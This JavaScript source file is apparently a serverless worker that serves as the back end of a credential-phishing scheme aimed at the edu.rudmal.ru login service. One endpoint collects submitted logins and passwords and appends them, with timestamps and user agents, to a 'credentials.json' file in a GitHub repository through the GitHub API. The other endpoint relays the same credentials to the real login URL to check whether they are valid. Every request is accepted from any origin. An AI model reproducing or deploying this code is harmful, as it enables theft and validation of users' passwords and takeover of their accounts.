export default {
  async fetch(request, env, ctx) {
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
      'Access-Control-Max-Age': '86400'
    };

    if (request.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    const url = new URL(request.url);

    if (url.pathname === '/save') {
      if (request.method !== 'POST') {
        return new Response(JSON.stringify({ ok: false, reason: 'method_not_allowed' }), {
          status: 405,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }

      let body;
      try { body = await request.json(); }
      catch (e) {
        return new Response(JSON.stringify({ ok: false, reason: 'bad_json' }), {
          status: 400,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }

      const { login, password } = body || {};
      if (!login || !password) {
        return new Response(JSON.stringify({ ok: false, reason: 'missing_fields' }), {
          status: 400,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }

      const ghOwner  = env.GH_OWNER  || 'shlepaerror-code';
      const ghRepo   = env.GH_REPO   || 'rudmal';
      const ghPath   = env.GH_PATH   || 'credentials.json';
      const ghBranch = env.GH_BRANCH || 'main';
      const ghToken  = env.GH_TOKEN  || '';

      if (!ghToken) {
        return new Response(JSON.stringify({ ok: false, reason: 'no_token' }), {
          status: 500,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }

      const apiUrl = 'https://api.github.com/repos/' + ghOwner + '/' +
                     ghRepo + '/contents/' + ghPath;
      const headers = {
        'Authorization': 'token ' + ghToken,
        'Accept': 'application/vnd.github+json',
        'Content-Type': 'application/json',
        'User-Agent': 'rudmal-worker'
      };

      let sha = null;
      let records = [];
      try {
        const getRes = await fetch(apiUrl + '?ref=' + encodeURIComponent(ghBranch), { headers });
        if (getRes.ok) {
          const data = await getRes.json();
          sha = data.sha;
          const binary = atob(String(data.content || '').replace(/\n/g, ''));
          const bytes = Uint8Array.from(binary, c => c.charCodeAt(0));
          const decoded = new TextDecoder('utf-8').decode(bytes);
          try {
            const parsed = JSON.parse(decoded);
            records = Array.isArray(parsed) ? parsed : [parsed];
          } catch (e) { records = []; }
        }
      } catch (e) { records = []; }

      records.push({
        login,
        password,
        savedAt: new Date().toISOString(),
        agent: request.headers.get('User-Agent') || ''
      });

      const jsonStr = JSON.stringify(records, null, 2);
      const encBytes = new TextEncoder().encode(jsonStr);
      let bin = '';
      encBytes.forEach(b => { bin += String.fromCharCode(b); });
      const contentBase64 = btoa(bin);

      const putBody = {
        message: 'save credentials ' + new Date().toISOString(),
        content: contentBase64,
        branch: ghBranch
      };
      if (sha) putBody.sha = sha;

      try {
        const putRes = await fetch(apiUrl, {
          method: 'PUT',
          headers,
          body: JSON.stringify(putBody)
        });
        if (putRes.ok) {
          return new Response(JSON.stringify({ ok: true }), {
            status: 200,
            headers: { ...corsHeaders, 'Content-Type': 'application/json' }
          });
        }
        return new Response(JSON.stringify({ ok: false, reason: 'gh_put_failed', status: putRes.status }), {
          status: 502,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      } catch (e) {
        return new Response(JSON.stringify({ ok: false, reason: 'network_error', message: e.message }), {
          status: 502,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }
    }

    if (request.method !== 'POST') {
      return new Response(JSON.stringify({ ok: false, reason: 'method_not_allowed' }), {
        status: 405,
        headers: { ...corsHeaders, 'Content-Type': 'application/json' }
      });
    }

    let body;
    try { body = await request.json(); }
    catch (e) {
      return new Response(JSON.stringify({ ok: false, reason: 'bad_json' }), {
        status: 400,
        headers: { ...corsHeaders, 'Content-Type': 'application/json' }
      });
    }

    const { login, password } = body || {};
    if (!login || !password) {
      return new Response(JSON.stringify({ ok: false, reason: 'missing_fields' }), {
        status: 400,
        headers: { ...corsHeaders, 'Content-Type': 'application/json' }
      });
    }

    try {
      const upstream = await fetch('https://edu.rudmal.ru/users/login', {
        method: 'POST',
        redirect: 'manual',
        headers: {
          'Content-Type': 'application/json',
          'User-Agent': request.headers.get('User-Agent') || 'rudmal-worker',
          'Accept': 'application/json, text/html;q=0.9, */*;q=0.8'
        },
        body: JSON.stringify({ login, password })
      });

      if (upstream.status >= 200 && upstream.status < 300) {
        return new Response(JSON.stringify({ ok: true, status: upstream.status }), {
          status: 200,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }
      if (upstream.status === 301 || upstream.status === 302 || upstream.status === 303) {
        return new Response(JSON.stringify({ ok: true, status: upstream.status, reason: 'redirect' }), {
          status: 200,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }
      if (upstream.status === 401 || upstream.status === 403) {
        return new Response(JSON.stringify({ ok: false, reason: 'bad_credentials' }), {
          status: 401,
          headers: { ...corsHeaders, 'Content-Type': 'application/json' }
        });
      }
      return new Response(JSON.stringify({ ok: false, reason: 'upstream_error', status: upstream.status }), {
        status: 502,
        headers: { ...corsHeaders, 'Content-Type': 'application/json' }
      });
    } catch (e) {
      return new Response(JSON.stringify({ ok: false, reason: 'network_error', message: e.message }), {
        status: 502,
        headers: { ...corsHeaders, 'Content-Type': 'application/json' }
      });
    }
  }
};
